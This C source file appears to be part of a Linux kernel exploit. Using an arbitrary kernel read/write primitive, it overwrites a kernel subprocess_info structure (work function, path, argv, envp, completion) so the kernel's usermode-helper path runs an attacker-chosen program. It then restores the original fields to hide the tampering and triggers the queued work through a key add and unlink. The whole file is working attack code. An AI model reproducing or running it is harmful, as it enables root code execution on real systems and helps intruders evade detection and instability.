#define _DEFAULT_SOURCE 1
/* SPDX-License-Identifier: Apache-2.0 */
#include "support/umh_core.h"

#include <unistd.h>

#include <stddef.h>
#include <sys/syscall.h>

static int cw(const struct umh_core_io *io, uint64_t addr, uint64_t value)
{
    uint64_t got = 0;

    if (!io || !io->write64 || !io->read64) return -1;
    if (io->write64(io->ctx, addr, value) != 0) return -1;
    if (io->read64(io->ctx, addr, &got) != 0) return -1;
    return got == value ? 0 : -1;
}

static uint32_t field_offset_pre(const struct umh_core_facts *f, int field)
{
    switch (field)
    {
    case UMH_FIELD_FUNC: return f->work_func;
    case UMH_FIELD_COMPLETE: return f->sub_complete;
    case UMH_FIELD_PATH: return f->sub_path;
    case UMH_FIELD_ARGV: return f->sub_argv;
    case UMH_FIELD_ENVP: return f->sub_envp;
    case UMH_FIELD_WAIT: return f->sub_wait;
    case UMH_FIELD_INIT: return f->sub_init;
    case UMH_FIELD_CLEANUP: return f->sub_cleanup;
    default: return 0;
    }
}

/* Refuses a host whose profile says any overwritten field is not restorable.
 * Shared by callers that want to log the refusal before calling queue. */
int umh_core_host_restorable(const struct umh_core_facts *f)
{
    int i;

    if (!f || !f->host.restorable) return 0;
    for (i = 0; i < UMH_FIELD_COUNT; i++)
        if (!f->host.has[i]) return 0;
    return 1;
}

int umh_core_queue(const struct umh_core_io *io, struct umh_core_facts *f,
                   uint64_t text_base, uint64_t path, uint64_t arg0,
                   uint64_t arg1, uint64_t arg2, uint64_t argv_alias,
                   uint64_t comp_alias, uint64_t envp_alias)
{
    uint64_t host, list, vals[UMH_FIELD_COUNT];
    int i;

    if (!io || !f || !io->write64 || !io->read64) return -2;
    f->host.queued = 0;
    f->host.live_originals = 0;
    if (!umh_core_host_restorable(f)) return -2;

    /* Capture the LIVE original qwords before writing anything. A failed read
     * refuses the patch up front and never touches host state. */
    host = text_base + f->host.symbol;
    for (i = 0; i < UMH_FIELD_COUNT; i++)
    {
        uint64_t v = 0;
        if (io->read64(io->ctx, host + field_offset_pre(f, i), &v) != 0)
            return -2;
        vals[i] = v;
    }
    for (i = 0; i < UMH_FIELD_COUNT; i++)
    {
        f->host.original[i] = vals[i];
        f->host.has[i] = 1;
    }
    f->host.live_originals = 1;

    /* argv array and the forged completion in the scratch window. */
    if (cw(io, argv_alias, arg0) != 0) return -1;
    if (cw(io, argv_alias + 8, arg1) != 0) return -1;
    if (cw(io, argv_alias + 16, arg2) != 0) return -1;
    list = comp_alias + f->comp_task_list;
    if (cw(io, list, list) != 0) return -1;
    if (cw(io, list + 8, list) != 0) return -1;
    /* Host fields from here on: mark queued before the first host write so a
     * mid-sequence failure is still restored on the way out. */
    f->host.queued = 1;
    if (cw(io, host + f->sub_envp, envp_alias) != 0) return -1;
    if (cw(io, host + f->sub_wait, 0) != 0) return -1;
    if (cw(io, host + f->sub_init, 0) != 0) return -1;
    if (cw(io, host + f->sub_cleanup, 0) != 0) return -1;
    if (cw(io, host + f->sub_complete, comp_alias) != 0) return -1;
    if (cw(io, host + f->sub_path, path) != 0) return -1;
    if (cw(io, host + f->sub_argv, argv_alias) != 0) return -1;
    if (cw(io, host + f->work_func, text_base + f->exec_work) != 0) return -1;
    return 0;
}

static uint32_t field_offset(const struct umh_core_facts *f, int field)
{
    return field_offset_pre(f, field);
}

int umh_core_restore(const struct umh_core_io *io, struct umh_core_facts *f,
                     uint64_t text_base)
{
    uint64_t host;
    int ok = 1;

    if (!io || !f || !io->write64 || !io->read64) return -1;
    if (!f->host.queued) return 0;
    host = text_base + f->host.symbol;
    /* Kernel-thread completion barrier: call_usermodehelper_exec_async writes
     * sub_info->retval and then umh_complete does xchg(&complete, NULL) BEFORE
     * returning into userspace (or before do_exit on failure). Observing the
     * forged complete pointer replaced by 0 therefore proves the kernel has
     * made its LAST write to every borrowed sub_info slot (incl. retval inside
     * the sub_wait qword). After it, no kernel code touches those slots. */
    for (int w = 0; w < 400; w++)
    {
        uint64_t cur = 1;
        if (io->read64(io->ctx, host + f->sub_complete, &cur) == 0 && cur == 0)
        {
            usleep(1000);
            break;
        }
        usleep(10000);
    }

    /* Restore work.func FIRST once the completion barrier above has passed:
     * kernel field writes (retval and complete xchg) are already done, and
     * restoring the callback pointer in one write closes external re-queueing
     * immediately. Never short-circuit: attempt every field even on failure. */
    {
        const int order[UMH_FIELD_COUNT] = {
            UMH_FIELD_FUNC, UMH_FIELD_COMPLETE, UMH_FIELD_PATH, UMH_FIELD_ARGV,
            UMH_FIELD_ENVP, UMH_FIELD_WAIT, UMH_FIELD_INIT, UMH_FIELD_CLEANUP,
        };
        for (int k = 0; k < UMH_FIELD_COUNT; k++)
        {
            const int i = order[k];
            const uint64_t value = f->host.live_originals
                                       ? f->host.original[i]
                                       : (f->host.original[i] == 0 ? 0
                                                                   : text_base + f->host.original[i]);
            if (cw(io, host + field_offset(f, i), value) != 0)
                ok = 0;
        }
    }
    if (ok)
        f->host.queued = 0;
    return ok ? 0 : -1;
}

int umh_core_trigger_key_gc(void)
{
    long key = syscall(SYS_add_key, "user", "ghostlock", "x", 1,
                       -2 /* KEY_SPEC_PROCESS_KEYRING */);
    long rc;

    if (key < 0) return 0;
    rc = syscall(SYS_keyctl, 9 /* KEYCTL_UNLINK */, key,
                 -2 /* KEY_SPEC_PROCESS_KEYRING */, 0, 0);
    return rc == 0;
}
